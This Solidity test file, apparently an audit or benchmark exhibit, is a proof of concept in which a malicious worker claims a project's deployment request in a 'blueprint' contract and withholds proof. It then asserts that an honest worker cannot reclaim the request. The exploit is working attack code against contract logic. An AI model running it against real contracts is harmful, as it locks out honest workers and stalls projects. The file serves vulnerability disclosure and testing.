// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_509_L08_r1 is ExhibitHarness {
    address private constant PROJECT_OWNER = address(0xB0B);
    address private constant WORKER_B = address(0xBEEF);
    address private constant ATTACKER_A = address(0xBAD);

    function _createDeploymentRequest(address owner, bytes32 pid, string memory proposal)
        private
        returns (bytes32 reqId)
    {
        vm.prank(owner);
        reqId = blueprint.createProjectIDAndDeploymentRequest(pid, proposal, "https://server.example");
    }

    function exploit() internal override {
        _attacker(ATTACKER_A);
        _impact("token_decimals", 18);

        bytes32 projectId1 = keccak256("project-1");
        bytes32 projectId2 = keccak256("project-2");

        bytes32 requestID1 = _createDeploymentRequest(PROJECT_OWNER, projectId1, "proposal-1");
        bytes32 requestID2 = _createDeploymentRequest(PROJECT_OWNER, projectId2, "proposal-2");

        // Before attack: honest worker B can pick up a fresh deployment request.
        vm.prank(WORKER_B);
        bool okBefore = _probe(
            "workerB_submitDeploymentRequest",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", projectId2, requestID2)
        );
        assertTrue(okBefore, "honest worker B should be able to pick up a fresh request");

        // Attack: malicious worker A picks up project 1's request and withholds proof.
        vm.prank(ATTACKER_A);
        blueprint.submitDeploymentRequest(projectId1, requestID1);

        // After attack: honest worker B cannot rescue/overwrite the pickup.
        vm.prank(WORKER_B);
        bool okAfter = _probe(
            "workerB_submitDeploymentRequest",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", projectId1, requestID1)
        );
        assertFalse(okAfter, "honest worker B must not be able to overwrite malicious worker A's pickup");

        (, address assignedWorker) = blueprint.requestDeploymentStatus(requestID1);
        assertEq(assignedWorker, ATTACKER_A, "request remains assigned to malicious worker A");
    }
}
